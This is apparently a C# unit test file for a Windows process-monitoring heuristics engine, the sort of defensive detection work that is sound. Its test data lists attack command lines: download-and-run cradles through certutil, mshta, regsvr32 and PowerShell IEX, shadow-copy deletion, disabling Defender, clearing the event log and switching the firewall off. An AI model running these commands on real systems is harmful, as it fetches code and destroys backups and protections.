using CrioIce.Core;

namespace CrioIce.Tests;

public sealed class HeuristicsTests
{
    private static readonly DateTime Now = new(2026, 12, 31, 12, 0, 0, DateTimeKind.Utc);

    private static ProcessRecord P(
        string name,
        string? command = null,
        Verdict? verdict = Verdict.Unsigned,
        LocationClass location = LocationClass.Other,
        ZoneInfo? zone = null,
        bool signed = false,
        string? original = null,
        DateTime? created = null,
        int pid = 100,
        int parentPid = 4) =>
        new(
            ProcessRecord.KeyOf(pid, Now), pid, parentPid, name, @"C:\Somewhere\" + name, command, null, null, 1,
            IntegrityLevel.Medium, false, Now,
            new FileFacts(@"C:\Somewhere\" + name, true, 10, CreatedUtc: created, Sha256: new string('A', 64), OriginalFileName: original),
            signed ? new SignatureInfo(SignatureState.Valid, SignatureKind.Embedded, Signer: "Contoso Ltd") : SignatureInfo.NotSigned,
            location, zone, verdict, [new Reason(ReasonCodes.TrustedPublisher, "Earlier reason.")]);

    private static string[] Rules(ProcessRecord process, ProcessRecord? parent = null) =>
        [.. Heuristics.Evaluate(process, parent, Now).Select(h => h.Rule)];

    [Fact]
    public void AnOrdinaryProcessMatchesNothing()
    {
        Assert.Empty(Rules(P("notepad.exe", @"notepad.exe C:\notes.txt", Verdict.System)));
        Assert.Empty(Rules(P("tool.exe", null)));
    }

    [Theory]
    [InlineData(LocationClass.Temp, true)]
    [InlineData(LocationClass.Downloads, true)]
    [InlineData(LocationClass.Removable, true)]
    [InlineData(LocationClass.Other, false)]
    public void RiskyLocationsCountForProgramsNobodyVouchesFor(LocationClass location, bool expected)
    {
        Assert.Equal(expected, Rules(P("tool.exe", location: location)).Contains(RuleCodes.RiskyLocation));

        // A trusted publisher's installer running from Downloads is ordinary.
        Assert.DoesNotContain(RuleCodes.RiskyLocation, Rules(P("tool.exe", verdict: Verdict.Trusted, location: location)));
    }

    [Fact]
    public void AFreshUnsignedDownloadCounts()
    {
        var internet = new ZoneInfo(3);
        Assert.Contains(RuleCodes.FreshDownload, Rules(P("a.exe", zone: internet, created: Now.AddHours(-2))));

        Assert.DoesNotContain(RuleCodes.FreshDownload, Rules(P("a.exe", zone: internet, created: Now.AddDays(-3))));        // old
        Assert.DoesNotContain(RuleCodes.FreshDownload, Rules(P("a.exe", zone: internet, created: Now.AddHours(-2), signed: true)));   // signed
        Assert.DoesNotContain(RuleCodes.FreshDownload, Rules(P("a.exe", zone: new ZoneInfo(1), created: Now.AddHours(-2))));   // intranet
        Assert.DoesNotContain(RuleCodes.FreshDownload, Rules(P("a.exe", created: Now.AddHours(-2))));                         // not downloaded
        Assert.DoesNotContain(RuleCodes.FreshDownload, Rules(P("a.exe", zone: internet, created: Now.AddHours(2))));          // clock in the future
    }

    [Theory]
    [InlineData("svchost.exe", "mimikatz.exe", true)]
    [InlineData("invoice.exe", "PsExec.c", true)]
    [InlineData("Tool-1.2-setup.exe", "setup.exe", false)]
    [InlineData("setup.exe", "Tool-Setup.exe", false)]
    [InlineData("chrome.exe", "chrome.exe", false)]
    [InlineData("notepad.exe", "NOTEPAD.EXE.MUI", false)]
    [InlineData("tool.exe", "", false)]
    public void ARenamedProgramCounts(string name, string original, bool expected)
    {
        Assert.Equal(expected, Rules(P(name, original: original)).Contains(RuleCodes.NameMismatch));
    }

    [Fact]
    public void RenamingIsNotHeldAgainstTrustedPrograms()
    {
        Assert.DoesNotContain(RuleCodes.NameMismatch, Rules(P("svchost.exe", verdict: Verdict.System, original: "other.exe")));
    }

    [Theory]
    [InlineData("invoice.pdf.exe", true)]
    [InlineData("Photo.JPG.scr", true)]
    [InlineData("report.docx.bat", true)]
    [InlineData("setup.exe", false)]
    [InlineData("my.tool.exe", false)]
    [InlineData("archive.pdf", false)]
    public void ADocumentNameWithAProgramEndingCounts(string name, bool expected)
    {
        Assert.Equal(expected, Rules(P(name)).Contains(RuleCodes.DoubleExtension));
    }

    [Theory]
    [InlineData("WINWORD.EXE", "powershell.exe", true)]
    [InlineData("excel.exe", "cmd.exe", true)]
    [InlineData("outlook.exe", "mshta.exe", true)]
    [InlineData("explorer.exe", "cmd.exe", false)]
    [InlineData("winword.exe", "splwow64.exe", false)]
    public void ADocumentProgramStartingAShellCounts(string parent, string child, bool expected)
    {
        var hit = Rules(P(child, verdict: Verdict.System), P(parent, verdict: Verdict.Trusted)).Contains(RuleCodes.DocumentSpawnsShell);
        Assert.Equal(expected, hit);
        Assert.DoesNotContain(RuleCodes.DocumentSpawnsShell, Rules(P(child, verdict: Verdict.System)));   // parent not known
    }

    [Theory]
    [InlineData("powershell.exe", "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", true)]
    [InlineData("pwsh.exe", "pwsh -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", true)]
    [InlineData("powershell.exe", "powershell -e^c \"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA\"", true)]
    [InlineData("powershell.exe", "powershell iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))", true)]
    [InlineData("powershell.exe", @"powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\backup.ps1", false)]
    [InlineData("powershell.exe", "powershell -enc short", false)]
    [InlineData("powershell.exe", "powershell [Convert]::FromBase64String($x) | Set-Content out.bin", false)]
    [InlineData("cmd.exe", "cmd /c echo -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", false)]
    public void EncodedPowerShellCounts(string name, string command, bool expected)
    {
        Assert.Equal(expected, Rules(P(name, command, Verdict.System)).Contains(RuleCodes.EncodedPowerShell));
    }

    [Theory]
    [InlineData("certutil.exe", "certutil -urlcache -split -f http://example.test/a.exe a.exe", true)]
    [InlineData("certutil.exe", @"certutil -hashfile C:\a.exe SHA256", false)]
    [InlineData("bitsadmin.exe", @"bitsadmin /transfer job https://example.test/a.exe C:\a.exe", true)]
    [InlineData("bitsadmin.exe", "bitsadmin /list", false)]
    [InlineData("mshta.exe", "mshta https://example.test/a.hta", true)]
    [InlineData("mshta.exe", "mshta vbscript:Execute(\"x\")", true)]
    [InlineData("mshta.exe", @"mshta C:\Program Files\App\help.hta", false)]
    [InlineData("regsvr32.exe", "regsvr32 /s /n /u /i:https://example.test/a.sct scrobj.dll", true)]
    [InlineData("regsvr32.exe", @"regsvr32 /s C:\Windows\System32\vbscript.dll", false)]
    [InlineData("rundll32.exe", "rundll32 javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)", true)]
    [InlineData("rundll32.exe", "rundll32 shell32.dll,Control_RunDLL", false)]
    [InlineData("msiexec.exe", "msiexec /q /i https://example.test/a.msi", true)]
    [InlineData("msiexec.exe", @"msiexec /i C:\Downloads\tool.msi /qn", false)]
    [InlineData("powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://example.test/a.ps1')", true)]
    [InlineData("powershell.exe", "powershell iwr https://example.test/a.exe -OutFile a.exe; Start-Process a.exe", true)]
    [InlineData("powershell.exe", "powershell Invoke-WebRequest https://example.test/page -OutFile page.html", false)]
    [InlineData("curl.exe", "curl https://example.test/a.exe -o a.exe", false)]
    public void DownloadingWithABuiltInToolCounts(string name, string command, bool expected)
    {
        Assert.Equal(expected, Rules(P(name, command, Verdict.System)).Contains(RuleCodes.DownloadWithSystemTool));
    }

    [Theory]
    [InlineData("vssadmin.exe", "vssadmin delete shadows /all /quiet", true)]
    [InlineData("cmd.exe", "cmd /c vssadmin.exe Delete Shadows /All /Quiet & bcdedit /set {default} recoveryenabled No", true)]
    [InlineData("wmic.exe", "wmic shadowcopy delete", true)]
    [InlineData("wbadmin.exe", "wbadmin delete catalog -quiet", true)]
    [InlineData("bcdedit.exe", "bcdedit /set {default} bootstatuspolicy ignoreallfailures", true)]
    [InlineData("powershell.exe", "powershell Get-WmiObject Win32_Shadowcopy | ForEach-Object { $_.Delete() }", true)]
    [InlineData("vssadmin.exe", "vssadmin list shadows", false)]
    [InlineData("bcdedit.exe", "bcdedit /enum", false)]
    [InlineData("wbadmin.exe", "wbadmin start backup -backupTarget:E:", false)]
    public void DeletingBackupsCounts(string name, string command, bool expected)
    {
        var hits = Heuristics.Evaluate(P(name, command, Verdict.System), null, Now);
        Assert.Equal(expected, hits.Any(h => h.Rule == RuleCodes.DeletesBackups));
        if (expected)
        {
            Assert.True(hits.Sum(h => h.Points) >= Heuristics.HighAt);   // on its own a high alert
        }
    }

    [Theory]
    [InlineData("powershell.exe", "powershell Set-MpPreference -DisableRealtimeMonitoring $true", true)]
    [InlineData("powershell.exe", @"powershell Add-MpPreference -ExclusionPath C:\Users\Public", true)]
    [InlineData("sc.exe", "sc stop WinDefend", true)]
    [InlineData("net.exe", "net stop crioice", true)]
    [InlineData("wevtutil.exe", "wevtutil cl Security", true)]
    [InlineData("netsh.exe", "netsh advfirewall set allprofiles state off", true)]
    [InlineData("powershell.exe", "powershell Set-MpPreference -DisableRealtimeMonitoring $false", false)]
    [InlineData("powershell.exe", "powershell Get-MpPreference", false)]
    [InlineData("sc.exe", "sc query WinDefend", false)]
    [InlineData("sc.exe", "sc stop Spooler", false)]
    [InlineData("wevtutil.exe", "wevtutil qe Security /c:5", false)]
    [InlineData("netsh.exe", "netsh advfirewall show allprofiles", false)]
    public void SwitchingProtectionOffCounts(string name, string command, bool expected)
    {
        Assert.Equal(expected, Rules(P(name, command, Verdict.System)).Contains(RuleCodes.DisablesProtection));
    }

    [Theory]
    [InlineData("  PowerShell   -Enc  ABC ", "powershell -enc abc")]
    [InlineData("po^wer\"\"shell `-e'n'c", "powershell -enc")]
    [InlineData("", "")]
    [InlineData(null, "")]
    public void CommandLinesAreMadeComparable(string? raw, string expected)
    {
        Assert.Equal(expected, Heuristics.Normalize(raw));
    }

    [Fact]
    public void AScoreRaisesButNeverLowersAVerdict()
    {
        Assert.Equal(Verdict.Suspicious, Heuristics.Raise(Verdict.System, Heuristics.AlertAt));
        Assert.Equal(Verdict.Suspicious, Heuristics.Raise(null, 90));
        Assert.Equal(Verdict.Malicious, Heuristics.Raise(Verdict.Malicious, 90));
        Assert.Equal(Verdict.Trusted, Heuristics.Raise(Verdict.Trusted, Heuristics.AlertAt - 1));
        Assert.Null(Heuristics.Raise(null, 0));
    }

    [Fact]
    public void ScoringAddsHitsRiskAndReasons()
    {
        var word = P("winword.exe", verdict: Verdict.Trusted, pid: 50);
        var shell = P("powershell.exe", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA", Verdict.System, parentPid: 50);

        var scored = ProcessInventory.Score(shell, word, Now);

        Assert.Equal(65, scored.Risk);
        Assert.Equal(Verdict.Suspicious, scored.Verdict);
        Assert.Equal(2, scored.Hits.Count);
        Assert.Equal(RuleCodes.DocumentSpawnsShell, scored.Reasons[0].Code);   // the weightiest first
        Assert.Equal("Earlier reason.", scored.Reasons[^1].Text);              // what was known before is kept
        Assert.DoesNotContain(scored.Reasons, r => r.Text.Contains("SQBF", StringComparison.Ordinal));   // never the command line
    }

    [Fact]
    public void ALowScoreLeavesTheVerdictAndReasonsAlone()
    {
        var scored = ProcessInventory.Score(P("tool.exe", location: LocationClass.Temp), null, Now);

        Assert.Equal(15, scored.Risk);
        Assert.Equal(Verdict.Unsigned, scored.Verdict);
        Assert.Single(scored.Reasons);
        Assert.Single(scored.Hits);

        var calm = P("tool.exe");
        Assert.Same(calm, ProcessInventory.Score(calm, null, Now));
    }
}
